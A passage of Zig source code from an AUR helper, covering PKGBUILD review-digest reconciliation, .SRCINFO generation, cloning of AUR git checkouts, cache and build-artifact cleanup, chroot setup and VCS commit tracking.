    /// SRCINFO generation may perform the builder's controlled pkgver/pkgrel
    /// edit. Carry that edit into the parent's approval without accepting any
    /// other checkout changes, including changes to another split member's files.
    fn reconcilePreparedPkgver(
        self: *Self,
        prepared: *PreparedPackage,
        original_review: *const package_builder.PreparedPkgbuildReview,
        names: []const []const u8,
    ) !void {
        const updated = try std.Io.Dir.cwd().readFileAlloc(self.io(), prepared.pkgbuild_path, self.allocator, .limited(max_file_size));
        errdefer self.allocator.free(updated);
        const changed_version = try package_builder.pkgver_update.extractChange(self.allocator, prepared.new_pkgbuild, updated);
        defer if (changed_version) |value| self.allocator.free(value);

        // Derive the expected digest from the ORIGINAL reviewed file snapshots,
        // never from whatever happens to be on disk after the child returns.
        var controlled_review = original_review.*;
        controlled_review.digest = package_builder.pkgbuild_review.digestPreparedReview(updated, original_review.reviewed_files);
        try controlled_review.verifyCurrent(self.allocator, self.io(), prepared.pkgbuild_path, prepared.cache_path);

        const builds = try self.allocator.alloc(PkgbuildInfo, names.len);
        var parsed_count: usize = 0;
        defer {
            for (builds[0..parsed_count]) |*info| info.deinit(self.allocator);
            self.allocator.free(builds);
        }
        for (names, builds) |name, *info| {
            info.* = try (pkgbuild_parser.PkgbuildParser{
                .allocator = self.allocator,
                .io = self.io(),
                .selected_package_name = name,
                .package_carch = self.shellybuild_config.build.carch,
            }).parser_content(updated, prepared.cache_path);
            parsed_count += 1;
        }
        var refreshed = try package_builder.preparePkgbuildReview(self.allocator, self.io(), prepared.cache_path, updated, builds);
        defer refreshed.deinit();
        if (!std.mem.eql(u8, &controlled_review.digest, &refreshed.digest)) return error.ReviewedPkgbuildChanged;

        var info = try (pkgbuild_parser.PkgbuildParser{
            .allocator = self.allocator,
            .io = self.io(),
            .selected_package_name = prepared.package_name,
            .package_carch = self.shellybuild_config.build.carch,
        }).parser_content(updated, prepared.cache_path);
        errdefer info.deinit(self.allocator);
        var validation = try validatePkgbuildInfo(self.allocator, self.io(), &info, prepared.cache_path, updated);
        errdefer validation.deinit(self.allocator);
        // The manager's digest and the complete builder review use different
        // input sets. Recompute the former only after validating the latter.
        const digest = try reviewDigest(self.allocator, self.io(), prepared.cache_path, updated, &info);
        try refreshed.verifyCurrent(self.allocator, self.io(), prepared.pkgbuild_path, prepared.cache_path);
        if (prepared.target_commit.len != 0) {
            const commit = try self.readCheckoutCommit(prepared.cache_path);
            defer self.allocator.free(commit);
            if (!std.mem.eql(u8, commit, prepared.target_commit)) return error.ReviewedCheckoutChanged;
        }

        // All fallible work is complete. Only an existing matching approval
        // may follow this controlled edit; reconciliation never grants approval.
        if (self.approved_pkgbuild_reviews.getPtr(prepared.package_base)) |approval| {
            if (std.mem.eql(u8, approval.commit, prepared.target_commit) and
                std.mem.eql(u8, &approval.digest, &prepared.digest)) approval.digest = digest;
        }
        self.allocator.free(prepared.new_pkgbuild);
        prepared.info.deinit(self.allocator);
        prepared.validation_results.deinit(self.allocator);
        prepared.new_pkgbuild = updated;
        prepared.info = info;
        prepared.validation_results = validation;
        prepared.digest = digest;
        if (changed_version != null) {
            if (prepared.dependency_metadata) |*metadata| metadata.deinit(self.allocator);
            prepared.dependency_metadata = null;
        }
    }

    fn generateReviewedSrcinfoWithCommand(
        self: *Self,
        command_path: []const u8,
        prepared: *const PreparedPackage,
        reviewed_digest: package_builder.pkgbuild_review.Digest,
        purpose: SrcinfoPurpose,
    ) ![]u8 {
        const digest_hex = std.fmt.bytesToHex(reviewed_digest, .lower);
        var arguments: std.ArrayList([]const u8) = .empty;
        defer arguments.deinit(self.allocator);
        try arguments.appendSlice(
            self.allocator,
            &.{
                "build",
                "--makesrcinfo",
                "--review-digest",
                &digest_hex,
                "--no-confirm",
                prepared.pkgbuild_path,
            },
        );
        if (purpose == .dependencies) try arguments.append(self.allocator, "--metadata-only");
        if (self.config_path) |path| try arguments.appendSlice(self.allocator, &.{ "--config", path });
        var command = try builder.invokingUserCleanCommand(
            self.allocator,
            self.io(),
            self.environ,
            command_path,
            arguments.items,
        );
        defer command.deinit(self.allocator);
        var result = try builder.runWithEnvironment(
            self.allocator,
            self.io(),
            self.environ,
            command.asConst(),
            prepared.cache_path,
            120,
        );
        defer result.deinit(self.allocator);
        return self.readSrcinfoCommandResult(prepared.package_name, &result);
    }

    fn readSrcinfoCommandResult(self: *Self, package_name: []const u8, result: *const builder.ProcessResult) ![]u8 {
        if (result.exit_code != 0) {
            const message = try std.fmt.allocPrint(
                self.allocator,
                "Could not generate .SRCINFO for {f} (exit code {d}).\n{s}{f}",
                .{
                    diagnostics.safe(package_name),
                    result.exit_code,
                    if (result.stderr.len > 16 * 1024) "[earlier output omitted]\n" else "",
                    diagnostics.safe(result.stderr[result.stderr.len - @min(result.stderr.len, 16 * 1024) ..]),
                },
            );
            defer self.allocator.free(message);
            if (self.dispatcher.operation) |operation| {
                operation.reportError(error.BuildFailed, message, "metadata", result.exit_code, false);
            } else {
                self.dispatcher.raiseError(.{ .message = message });
            }
            return error.BuildFailed;
        }
        return self.allocator.dupe(u8, result.stdout);
    }

    fn generateReviewedSrcinfoInProcess(
        self: *Self,
        prepared: *const PreparedPackage,
        package_builds: []PkgbuildInfo,
        requested_names: []const []const u8,
        review: *const package_builder.PreparedPkgbuildReview,
        purpose: SrcinfoPurpose,
    ) ![]u8 {
        // Match secureBuilderProcess: root-run tests must reach their metadata
        // fixtures, while production must reject root before evaluating PKGBUILDs.
        if (!builtin.is_test)
            try package_builder.requireNonRootEffectiveUid(std.c.geteuid());
        var standalone_context = operation_api.OperationContext.init(self.allocator, self.io());
        defer standalone_context.deinit();
        var standalone_operation: ?operation_api.Operation = null;
        var standalone_completion: operation_api.CompletionStatus = .failed;
        defer if (standalone_operation) |*active| active.finish(standalone_completion);
        const operation = self.dispatcher.operation orelse blk: {
            standalone_operation = standalone_context.begin(.{
                .backend = .aur,
                .kind = .build,
                .subject = prepared.package_name,
            });
            break :blk &standalone_operation.?;
        };

        const active_context = self.operation_context orelse operation.context;
        const work_directory = if (self.shellybuild_config.destinations.build) |build_root|
            try package_builder.uniqueWorkDirectory(
                self.allocator,
                self.io(),
                build_root,
                prepared.package_base,
            )
        else
            try self.allocator.dupe(u8, prepared.cache_path);
        defer self.allocator.free(work_directory);
        const ephemeral_work_directory = self.shellybuild_config.destinations.build != null;
        if (ephemeral_work_directory)
            try caller_io.makePath(self.allocator, self.io(), self.environ, work_directory);
        defer if (ephemeral_work_directory)
            caller_io.deleteTree(self.allocator, self.io(), self.environ, work_directory) catch {};

        var package_build = try package_builder.PackageBuilder.init(
            self.allocator,
            package_builds,
            active_context,
            self.shellybuild_config.*,
            requested_names,
            .{
                .run_check = false,
                .overwrite = false,
                .clean_after_success = false,
                .skip_source_pgp_verification = true,
                .sign = false,
                .start_directory = prepared.cache_path,
                .work_directory = work_directory,
                .package_destination = prepared.cache_path,
                .source_destination = prepared.cache_path,
                .log_destination = prepared.cache_path,
                .pkgbuild_path = prepared.pkgbuild_path,
                .native_database = package_builder.BuildDatabase.fromManager(self.alpm, self.config_path),
                .reviewed_pkgbuild_digest = review.digest,
                .install_scripts = review.install_scripts,
                .reviewed_files = review.reviewed_files,
                .build_all_members = true,
            },
            self.environ,
            self.io(),
        );
        defer package_build.deinit();
        var output: std.Io.Writer.Allocating = .init(self.allocator);
        errdefer output.deinit();
        switch (purpose) {
            .dependencies => try package_build.writeDependencySrcinfoWithOperation(operation, &output.writer),
            .refresh_version => try package_build.writeSrcinfoWithOperation(operation, &output.writer),
        }
        standalone_completion = .success;
        return output.toOwnedSlice();
    }

    fn readCachedPkgbuild(self: *Self, package_name: []const u8) !?[]u8 {
        const package_base = try self.resolvePkgbase(package_name);
        const primary_dir = try self.cachePath(package_base);
        defer self.allocator.free(primary_dir);
        const primary = try std.fs.path.join(self.allocator, &.{ primary_dir, "PKGBUILD" });
        defer self.allocator.free(primary);
        if (std.Io.Dir.cwd().readFileAlloc(self.io(), primary, self.allocator, .limited(max_file_size))) |content| return content else |_| {}
        const legacy_dir = try self.cachePath(package_name);
        defer self.allocator.free(legacy_dir);
        const legacy = try std.fs.path.join(self.allocator, &.{ legacy_dir, "PKGBUILD" });
        defer self.allocator.free(legacy);
        return std.Io.Dir.cwd().readFileAlloc(self.io(), legacy, self.allocator, .limited(max_file_size)) catch null;
    }

    fn resolvePkgbase(self: *Self, package_name: []const u8) ![]const u8 {
        try self.checkCancelled();
        if (!endpoints.isValidPackageBase(package_name)) return error.InvalidAurPackageBase;
        if (self.pkgbase_cache.get(package_name)) |cached| return cached;
        const remote = try self.aur_client.getPackageBase(package_name);
        defer self.allocator.free(remote);
        return self.cachePkgbase(package_name, remote);
    }

    /// Local identity is sufficient for cache cleanup, never for an AUR build.
    fn resolveCachedPkgbase(self: *Self, package_name: []const u8) ![]u8 {
        if (!endpoints.isValidPackageBase(package_name)) return error.InvalidAurPackageBase;
        if (try self.tryResolveFromSrcinfo(package_name)) |package_base| {
            return package_base;
        }
        if (try self.tryResolveFromGitRemote(package_name)) |package_base| {
            return package_base;
        }
        return self.allocator.dupe(u8, package_name);
    }

    fn clearPackageBaseCache(self: *Self) void {
        var entries = self.pkgbase_cache.iterator();
        while (entries.next()) |entry| {
            self.allocator.free(entry.key_ptr.*);
            self.allocator.free(entry.value_ptr.*);
        }
        self.pkgbase_cache.clearRetainingCapacity();
    }

    fn cachePkgbase(self: *Self, package_name: []const u8, package_base: []const u8) ![]const u8 {
        if (!endpoints.isValidPackageBase(package_base)) return error.InvalidAurPackageBase;
        if (self.pkgbase_cache.get(package_name)) |cached| return cached;
        const key = try self.allocator.dupe(u8, package_name);
        errdefer self.allocator.free(key);
        const value = try self.allocator.dupe(u8, package_base);
        errdefer self.allocator.free(value);
        try self.pkgbase_cache.put(key, value);
        return value;
    }

    fn tryResolveFromSrcinfo(self: *Self, package_name: []const u8) !?[]u8 {
        const direct_dir = try self.cachePath(package_name);
        defer self.allocator.free(direct_dir);
        if (try self.srcinfoPackageBase(direct_dir, package_name)) |package_base| return package_base;

        var root = std.Io.Dir.cwd().openDir(self.io(), self.cache_root, .{ .iterate = true }) catch return null;
        defer root.close(self.io());
        var iterator = root.iterate();
        while (try iterator.next(self.io())) |entry| {
            if (entry.kind != .directory) continue;
            const directory = try std.fs.path.join(self.allocator, &.{ self.cache_root, entry.name });
            defer self.allocator.free(directory);
            if (try self.srcinfoPackageBase(directory, package_name)) |package_base| return package_base;
        }
        return null;
    }

    /// Reads `.SRCINFO` package base, verifying Git origin for custom bases.
    fn srcinfoPackageBase(self: *Self, directory: []const u8, package_name: []const u8) !?[]u8 {
        const path = try std.fs.path.join(self.allocator, &.{ directory, ".SRCINFO" });
        defer self.allocator.free(path);
        var info = srcinfo.parseFile(self.allocator, self.io(), path) catch return null;
        defer info.deinit(self.allocator);
        if (!(info.contains(package_name) and info.package_base != null)) return null;
        const package_base = info.package_base.?;
        if (!self.usesOfficialAur() and !try self.checkoutOriginMatchesBase(directory, package_base)) return null;
        return @as(?[]u8, try self.allocator.dupe(u8, package_base));
    }

    /// Checks that a checkout's origin remote matches the configured AUR base.
    fn checkoutOriginMatchesBase(self: *Self, directory: []const u8, package_base: []const u8) !bool {
        const git_directory = try std.fs.path.join(self.allocator, &.{ directory, ".git" });
        defer self.allocator.free(git_directory);
        _ = std.Io.Dir.cwd().statFile(self.io(), git_directory, .{}) catch return false;
        var result = try self.runAsInvokingUser(&.{ "git", "-C", directory, "remote", "get-url", "origin" }, null, null);
        defer result.deinit(self.allocator);
        if (result.exit_code != 0) return false;
        const parsed = (try parseAurGitRemote(self.allocator, self.aur_git_base_url, std.mem.trim(u8, result.stdout, " \t\r\n"))) orelse return false;
        defer self.allocator.free(parsed);
        return std.mem.eql(u8, parsed, package_base);
    }

    fn tryResolveFromGitRemote(self: *Self, package_name: []const u8) !?[]u8 {
        const directory = try self.cachePath(package_name);
        defer self.allocator.free(directory);
        const git_directory = try std.fs.path.join(self.allocator, &.{ directory, ".git" });
        defer self.allocator.free(git_directory);
        _ = std.Io.Dir.cwd().statFile(self.io(), git_directory, .{}) catch return null;
        var result = try self.runAsInvokingUser(&.{ "git", "-C", directory, "remote", "get-url", "origin" }, null, null);
        defer result.deinit(self.allocator);
        if (result.exit_code != 0) return null;
        return parseAurGitRemote(self.allocator, self.aur_git_base_url, std.mem.trim(u8, result.stdout, " \t\r\n"));
    }

    fn downloadPackage(self: *Self, package_name: []const u8) !bool {
        const package_base = try self.resolvePkgbase(package_name);
        return self.downloadPackageBase(package_base);
    }

    /// Clones or updates `{base}/{pkgbase}.git`, replacing mismatched remotes.
    fn downloadPackageBase(self: *Self, package_base: []const u8) !bool {
        const cache_path = try self.cachePath(package_base);
        defer self.allocator.free(cache_path);
        const expected_remote = try endpoints.gitRemoteUrl(self.allocator, self.aur_git_base_url, package_base);
        defer self.allocator.free(expected_remote);
        const git_dir = try std.fs.path.join(self.allocator, &.{ cache_path, ".git" });
        defer self.allocator.free(git_dir);
        var clone_needed = true;
        if (std.Io.Dir.cwd().statFile(self.io(), git_dir, .{})) |_| {
            var remote = try self.runAsInvokingUser(&.{ "git", "-C", cache_path, "remote", "get-url", "origin" }, null, null);
            defer remote.deinit(self.allocator);
            if (remote.exit_code == 0 and std.mem.eql(u8, std.mem.trim(u8, remote.stdout, " \t\r\n"), expected_remote)) {
                // pull.rebase in the user's config would refuse a dirty checkout.
                var pull = try self.runAsInvokingUser(&.{ "git", "-C", cache_path, "pull", "--ff-only", "--no-rebase" }, null, null);
                defer pull.deinit(self.allocator);
                clone_needed = pull.exit_code != 0;
            }
        } else |_| {}
        if (clone_needed) {
            if (!(try self.removeCacheDirectory(cache_path))) return false;
            var clone = try self.runAsInvokingUser(&.{ "git", "clone", expected_remote, cache_path }, null, null);
            defer clone.deinit(self.allocator);
            if (clone.exit_code != 0) return false;
        }
        const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
        defer self.allocator.free(pkgbuild_path);
        _ = std.Io.Dir.cwd().statFile(self.io(), pkgbuild_path, .{}) catch return false;
        return true;
    }

    fn downloadPackageAtCommit(self: *Self, package_name: []const u8, commit: []const u8) !bool {
        const package_base = try self.resolvePkgbase(package_name);
        const cache_path = try self.cachePath(package_base);
        defer self.allocator.free(cache_path);
        const remote = try endpoints.gitRemoteUrl(self.allocator, self.aur_git_base_url, package_base);
        defer self.allocator.free(remote);
        if (!(try self.removeCacheDirectory(cache_path))) return false;
        var clone = try self.runAsInvokingUser(&.{ "git", "clone", remote, cache_path }, null, null);
        defer clone.deinit(self.allocator);
        if (clone.exit_code != 0) return false;
        var checkout = try self.runAsInvokingUser(&.{ "git", "checkout", commit }, cache_path, null);
        defer checkout.deinit(self.allocator);
        if (checkout.exit_code != 0) return false;
        const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
        defer self.allocator.free(pkgbuild_path);
        _ = std.Io.Dir.cwd().statFile(self.io(), pkgbuild_path, .{}) catch return false;
        return true;
    }

    fn prepareBuildDirectory(self: *Self, cache_path: []const u8) !void {
        const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
        defer self.allocator.free(pkgbuild_path);
        if (std.Io.Dir.cwd().statFile(self.io(), pkgbuild_path, .{})) |_| {
            const previous_versions = try std.fs.path.join(self.allocator, &.{ cache_path, "PreviousVersions" });
            defer self.allocator.free(previous_versions);
            var mkdir = try self.runAsInvokingUser(&.{ "mkdir", "-p", previous_versions }, null, null);
            defer mkdir.deinit(self.allocator);
            if (mkdir.exit_code != 0) return error.CallerOperationFailed;
            if (mkdir.exit_code == 0) {
                var backup_count: usize = 0;
                if (std.Io.Dir.cwd().openDir(self.io(), previous_versions, .{ .iterate = true })) |directory_value| {
                    var directory = directory_value;
                    defer directory.close(self.io());
                    var iterator = directory.iterate();
                    while (try iterator.next(self.io())) |entry| {
                        if (entry.kind == .file and std.mem.startsWith(u8, entry.name, "PKGBUILD.")) backup_count += 1;
                    }
                } else |_| {}
                const backup_name = try std.fmt.allocPrint(self.allocator, "PKGBUILD.{d}", .{backup_count + 1});
                defer self.allocator.free(backup_name);
                const backup_path = try std.fs.path.join(self.allocator, &.{ previous_versions, backup_name });
                defer self.allocator.free(backup_path);
                var copy = try self.runAsInvokingUser(&.{ "cp", pkgbuild_path, backup_path }, null, null);
                defer copy.deinit(self.allocator);
                if (copy.exit_code != 0) return error.CallerOperationFailed;
            }
        } else |_| {}

        // remove only this pkgbase's old builds. downloaded or tracked
        // .pkg.tar.* sources stay in the cache.
        const srcinfo_path = try std.fs.path.join(self.allocator, &.{ cache_path, ".SRCINFO" });
        defer self.allocator.free(srcinfo_path);
        var info = srcinfo.parseFile(self.allocator, self.io(), srcinfo_path) catch return;
        defer info.deinit(self.allocator);
        var directory = std.Io.Dir.cwd().openDir(self.io(), cache_path, .{ .iterate = true }) catch return;
        defer directory.close(self.io());
        var iterator = directory.iterate();
        var stale_paths: std.ArrayList([]u8) = .empty;
        defer {
            for (stale_paths.items) |path| self.allocator.free(path);
            stale_paths.deinit(self.allocator);
        }
        while (try iterator.next(self.io())) |entry| {
            if (entry.kind != .file) continue;
            const built = for (info.package_names) |name| {
                if (builder.isBuiltPackageFileFor(entry.name, name)) break true;
            } else false;
            if (!built) continue;
            try stale_paths.append(self.allocator, try std.fs.path.join(self.allocator, &.{ cache_path, entry.name }));
        }
        for (stale_paths.items) |path| {
            var remove = try self.runAsInvokingUser(&.{ "rm", "-f", path }, null, null);
            defer remove.deinit(self.allocator);
            if (remove.exit_code != 0) return error.CallerOperationFailed;
        }
    }

    fn selectBuiltPackageFiles(
        self: *Self,
        cache_path: []const u8,
        requested_names: []const []const u8,
    ) ![][]u8 {
        const srcinfo_path = try std.fs.path.join(self.allocator, &.{ cache_path, ".SRCINFO" });
        defer self.allocator.free(srcinfo_path);
        if (srcinfo.parseFile(self.allocator, self.io(), srcinfo_path)) |info_value| {
            var info = info_value;
            defer info.deinit(self.allocator);
            const package_names: []const []const u8 = @ptrCast(info.package_names);
            return builder.selectBuiltPackageFilesForNames(
                self.allocator,
                self.io(),
                cache_path,
                requested_names,
                package_names,
            );
        } else |_| {
            return builder.selectBuiltPackageFilesForNames(
                self.allocator,
                self.io(),
                cache_path,
                requested_names,
                requested_names,
            );
        }
    }

    fn cleanBuildArtifacts(self: *Self, cache_path: []const u8) void {
        for ([_][]const u8{ "src", "pkg" }) |name| {
            const path = std.fs.path.join(self.allocator, &.{ cache_path, name }) catch continue;
            defer self.allocator.free(path);
            _ = std.Io.Dir.cwd().statFile(self.io(), path, .{}) catch continue;
            if (self.removeCacheDirectory(path) catch false) continue;
            const message = std.fmt.allocPrint(self.allocator, "Could not remove build artifacts from {0f}. The remaining files can be reviewed after the build.", .{diagnostics.safe(path)}) catch continue;
            defer self.allocator.free(message);
            self.raiseInfo(.debug_output, null, message, null, null);
        }
    }

    fn removeCacheDirectory(self: *Self, path: []const u8) !bool {
        _ = std.Io.Dir.cwd().statFile(self.io(), path, .{}) catch return true;
        if (self.runAsInvokingUser(&.{ "rm", "-rf", path }, null, null)) |result_value| {
            var result = result_value;
            defer result.deinit(self.allocator);
            if (result.exit_code == 0) return true;
        } else |_| {}
        return false;
    }

    fn buildExternalPackage(self: *Self, package_name: []const u8, cache_path: []const u8) !bool {
        if (self.use_chroot) try self.ensureChrootExists();
        var command = if (self.makepkg_command) |command_path|
            try builder.invokingUserCommand(self.allocator, self.io(), self.environ, command_path, &.{})
        else
            try builder.makechrootpkgCommand(self.allocator, self.io(), self.environ, self.chroot_path);
        defer command.deinit(self.allocator);
        var stream_context = BuildStreamContext{ .manager = self, .package_name = package_name };
        const exit_code = try builder.runStreamingWithEnvironmentOperation(
            self.allocator,
            self.io(),
            self.environ,
            command.asConst(),
            cache_path,
            null,
            .{ .function = forwardBuildLine, .data = &stream_context },
            self.dispatcher.operation,
        );
        return exit_code == 0;
    }

    fn ensureChrootExists(self: *Self) !void {
        const root = try std.fs.path.join(self.allocator, &.{ self.chroot_path, "root" });
        defer self.allocator.free(root);
        if (std.Io.Dir.cwd().statFile(self.io(), root, .{})) |_| {
            var update = try builder.runWithEnvironment(self.allocator, self.io(), self.environ, &.{ "arch-nspawn", root, "shelly", "upgrade", "-n" }, null, null);
            defer update.deinit(self.allocator);
        } else |_| {
            try std.Io.Dir.cwd().createDirPath(self.io(), self.chroot_path);
            var create = try builder.runWithEnvironment(self.allocator, self.io(), self.environ, &.{ "mkarchroot", root, "base-devel" }, null, null);
            defer create.deinit(self.allocator);
            if (create.exit_code != 0) return error.ChrootFailed;
        }
        const destination = try std.fs.path.join(self.allocator, &.{ root, "etc", "makepkg.conf" });
        defer self.allocator.free(destination);
        var copy = try builder.runWithEnvironment(self.allocator, self.io(), self.environ, &.{ "cp", "/etc/makepkg.conf", destination }, null, null);
        defer copy.deinit(self.allocator);
        if (copy.exit_code != 0) return error.ChrootFailed;
    }

    fn preferBinaryVariant(self: *Self, dependency: ParsedDependency) !ParsedDependency {
        if (hasNoBinRemapSuffix(dependency.name)) return dependency_resolver.cloneDependency(self.allocator, dependency);
        if (self.bin_variant_cache.get(dependency.name)) |cached| {
            var clone = try dependency_resolver.cloneDependency(self.allocator, dependency);
            if (cached) |name| {
                self.allocator.free(clone.name);
                clone.name = try self.allocator.dupe(u8, name);
            }
            return clone;
        }
        const bin_name = try std.fmt.allocPrint(self.allocator, "{s}-bin", .{dependency.name});
        defer self.allocator.free(bin_name);
        var resolved: ?[]const u8 = null;
        if (self.aur_client.getInfo(&.{bin_name})) |response_value| {
            var response = response_value;
            defer response.deinit(self.allocator);
            if (response.results.len > 0) {
                const candidate = response.results[0];
                if (std.mem.eql(u8, candidate.name, bin_name) and candidate.maintainer != null and candidate.maintainer.?.len > 0) {
                    if (dependency.operator.len == 0 or try version.satisfies(self.allocator, candidate.version, dependency.operator, dependency.version))
                        resolved = candidate.name;
                }
            }
        } else |_| {}
        const cache_key = try self.allocator.dupe(u8, dependency.name);
        errdefer self.allocator.free(cache_key);
        const cache_value = if (resolved) |name| try self.allocator.dupe(u8, name) else null;
        try self.bin_variant_cache.put(cache_key, cache_value);
        var clone = try dependency_resolver.cloneDependency(self.allocator, dependency);
        if (resolved) |name| {
            self.allocator.free(clone.name);
            clone.name = try self.allocator.dupe(u8, name);
        }
        return clone;
    }

    fn getVcsSourceEntries(self: *Self, package_name: []const u8) !?[]vcs.SourceEntry {
        const package_base = try self.resolvePkgbase(package_name);
        const cache_path = try self.cachePath(package_base);
        defer self.allocator.free(cache_path);
        const path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
        defer self.allocator.free(path);
        _ = std.Io.Dir.cwd().statFile(self.io(), path, .{}) catch {
            if (!(try self.downloadPackage(package_name))) return null;
        };
        var info = try (pkgbuild_parser.PkgbuildParser{ .allocator = self.allocator, .io = self.io() }).parser(path);
        defer info.deinit(self.allocator);
        const sources = info.source orelse return null;
        const entries = try vcs.parseSources(self.allocator, sources, &info.variables);
        return if (entries.len == 0) blk: {
            self.allocator.free(entries);
            break :blk null;
        } else entries;
    }

    fn getRemoteCommitSha(self: *Self, url: []const u8, branch: []const u8) !?[]u8 {
        const remote = try fetchRemoteSha(null, self.io(), self.environ, url, branch) orelse return null;
        return @as(?[]u8, try self.allocator.dupe(u8, remote.slice()));
    }

    fn updateVcsStoreForPackage(self: *Self, package_name: []const u8, _: []const u8) !void {
        if (!isVcsPackage(package_name)) return;
        const entries = try self.getVcsSourceEntries(package_name) orelse {
            self.raiseBestEffortFailure(package_name, vcs_metadata_update_warning, error.VcsSourceEntriesUnavailable);
            return;
        };
        defer vcs.deinitEntries(self.allocator, entries);
        for (entries) |*entry| {
            if (try self.getRemoteCommitSha(entry.url, entry.branch)) |sha| {
                self.allocator.free(entry.commit_sha);
                entry.commit_sha = sha;
            }
        }
        try self.vcs_store.set(package_name, entries);
        try self.markVcsUpsert(package_name);
        try self.saveVcsStore();
    }

    /// Records the commit a pinned install was actually built from, so the
    /// devel check compares upstream HEAD against what is installed rather
    /// than against HEAD (which would hide that a pinned build is behind).
    fn updateVcsStoreForPackageCommit(self: *Self, package_name: []const u8, built_commit: []const u8) !void {
        if (!isVcsPackage(package_name)) return;
        const entries = try self.getVcsSourceEntries(package_name) orelse {
            self.raiseBestEffortFailure(package_name, vcs_metadata_update_warning, error.VcsSourceEntriesUnavailable);
            return;
        };
        defer vcs.deinitEntries(self.allocator, entries);
        for (entries) |*entry| {
            const sha: ?[]u8 = if (built_commit.len != 0)
                try self.allocator.dupe(u8, built_commit)
            else
                try self.getRemoteCommitSha(entry.url, entry.branch);
            if (sha) |value| {
                self.allocator.free(entry.commit_sha);
                entry.commit_sha = value;
            }
        }
        try self.vcs_store.set(package_name, entries);
        try self.markVcsUpsert(package_name);
        try self.saveVcsStore();
    }

    fn importOtherAurHelperCaches(self: *Self) !void {
        const home = try builder.resolveInvokingUserHome(self.allocator, self.io(), self.environ);
        defer self.allocator.free(home);
        const foreign = try self.alpm.get_foreign_packages();
        defer alpm_bindings.libalpm.OwnedPackage.deinitSlice(self.allocator, foreign);
        for ([_][]const u8{ ".cache/paru/clone", ".cache/yay" }) |relative| {
            const source = try std.fs.path.join(self.allocator, &.{ home, relative });
            defer self.allocator.free(source);
            try self.importHelperCache(source, foreign);
        }
    }

    fn importHelperCache(self: *Self, source_root: []const u8, foreign: []const alpm_bindings.libalpm.OwnedPackage) !void {
        var directory = std.Io.Dir.cwd().openDir(self.io(), source_root, .{ .iterate = true }) catch return;
        defer directory.close(self.io());
        var iterator = directory.iterate();
        while (try iterator.next(self.io())) |entry| {
            if (entry.kind != .directory) continue;
            const source = try std.fs.path.join(self.allocator, &.{ source_root, entry.name });
            defer self.allocator.free(source);
            const pkgbuild = try std.fs.path.join(self.allocator, &.{ source, "PKGBUILD" });
            defer self.allocator.free(pkgbuild);
            _ = std.Io.Dir.cwd().statFile(self.io(), pkgbuild, .{}) catch continue;
            // For custom bases, require matching Git origin provenance before importing.
            if (!self.usesOfficialAur() and !try self.checkoutOriginMatchesBase(source, entry.name)) continue;
            var identity = try self.resolveCloneIdentity(source, entry.name);
            defer identity.deinit(self.allocator);
            var installed = false;
            const identity_names: []const []const u8 = @ptrCast(identity.package_names);
            for (foreign) |package| if (cloneIdentityMatches(identity.package_base, identity_names, package.name() orelse "")) {
                installed = true;
                break;
            };
            if (!installed) continue;
            const destination = try self.cachePath(identity.package_base);
            defer self.allocator.free(destination);
            if (std.Io.Dir.cwd().statFile(self.io(), destination, .{})) |_| continue else |_| {}
            var copy = try self.runAsInvokingUser(&.{ "cp", "-r", "--", source, destination }, null, null);
            defer copy.deinit(self.allocator);
            if (copy.exit_code == 0) {
                const git = try std.fs.path.join(self.allocator, &.{ destination, ".git" });
                defer self.allocator.free(git);
                _ = self.removeCacheDirectory(git) catch false;
            }
        }
    }

    fn resolveCloneIdentity(self: *Self, clone_directory: []const u8, fallback: []const u8) !CloneIdentity {
        const path = try std.fs.path.join(self.allocator, &.{ clone_directory, ".SRCINFO" });
        defer self.allocator.free(path);
        if (srcinfo.parseFile(self.allocator, self.io(), path)) |info_value| {
            var info = info_value;
            defer info.deinit(self.allocator);
            if (info.package_base) |base| return CloneIdentity.init(self.allocator, base, info.package_names);
        } else |_| {}

        const git_directory = try std.fs.path.join(self.allocator, &.{ clone_directory, ".git" });
        defer self.allocator.free(git_directory);
        if (std.Io.Dir.cwd().statFile(self.io(), git_directory, .{})) |_| {
            var remote = try self.runAsInvokingUser(&.{ "git", "-C", clone_directory, "remote", "get-url", "origin" }, null, null);
            defer remote.deinit(self.allocator);
            if (remote.exit_code == 0) {
                if (try parseAurGitRemote(self.allocator, self.aur_git_base_url, std.mem.trim(u8, remote.stdout, " \t\r\n"))) |package_base| {
                    defer self.allocator.free(package_base);
                    return CloneIdentity.init(self.allocator, package_base, &.{});
                }
            }
        } else |_| {}
        return CloneIdentity.init(self.allocator, fallback, &.{});
    }

    fn cachePath(self: *Self, package_base: []const u8) ![]u8 {
        if (!endpoints.isValidPackageBase(package_base)) return error.InvalidAurPackageBase;
        return std.fs.path.join(self.allocator, &.{ self.cache_root, package_base });
    }

    const VcsLock = struct {
        file: std.Io.File,
        io: std.Io,

        fn release(self: *VcsLock) void {
            self.file.unlock(self.io);
            self.file.close(self.io);
            self.* = undefined;
        }
    };

    fn markVcsChange(self: *Self, package_name: []const u8, change: VcsChange) !void {
        if (self.vcs_changes.getPtr(package_name)) |existing| {
            existing.* = change;
        } else {
            const key = try self.allocator.dupe(u8, package_name);
            errdefer self.allocator.free(key);
            try self.vcs_changes.put(key, change);
        }
        self.vcs_store_dirty = true;
    }

    fn markVcsUpsert(self: *Self, package_name: []const u8) !void {
        try self.markVcsChange(package_name, .upsert);
    }

    fn markVcsRemove(self: *Self, package_name: []const u8) !void {
        try self.markVcsChange(package_name, .remove);
    }

    fn clearVcsChanges(self: *Self) void {
        var keys = self.vcs_changes.keyIterator();
        while (keys.next()) |key| self.allocator.free(key.*);
        self.vcs_changes.clearRetainingCapacity();
        self.vcs_store_dirty = false;
    }

    /// Exclusive `flock` on a sidecar of `vcs.json`. The store is replaced via
    /// rename, so locking the store inode would not exclude later lockers; the
    /// sidecar is never replaced. Read-only access is enough for `LOCK_EX` and
    /// lets root and the invoking user share the same lock file.
    fn acquireVcsLock(self: *Self) !VcsLock {
        if (std.fs.path.dirname(self.vcs_store_path)) |parent|
            try caller_io.makePath(self.allocator, self.io(), self.environ, parent);
        const lock_path = try std.fmt.allocPrint(self.allocator, "{s}.lock", .{self.vcs_store_path});
        defer self.allocator.free(lock_path);
        const file = try std.Io.Dir.cwd().createFile(self.io(), lock_path, .{ .read = true, .truncate = false });
        errdefer file.close(self.io());
